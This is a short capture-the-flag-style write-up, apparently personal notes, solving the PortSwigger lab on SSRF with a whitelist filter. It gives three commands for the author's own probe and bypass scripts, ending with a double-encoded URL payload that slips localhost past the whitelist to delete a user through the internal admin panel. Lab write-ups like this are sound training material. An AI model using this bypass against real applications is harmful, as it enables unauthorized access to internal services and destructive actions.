# SSRF with whitelist-based input filter

https://portswigger.net/web-security/ssrf/lab-ssrf-with-whitelist-filter

## Exploit

1. Confirm the direct request is blocked (non-blind, no-defence fails):
   `python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target http://localhost/admin`
2. Iterate the cheat sheet to find a pattern the filter lets through:
   `python -m lib.ssrf.bypass <lab-url> --path /product/stock --param stockApi --internal localhost --allowed stock.weliketoshop.net`
3. Read the body (not the status) for the winner, then fire it with the admin path; here a double-encoded # smuggles localhost past the whitelist (localhost:80%2523@stock.weliketoshop.net):
   `python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target 'http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos'`
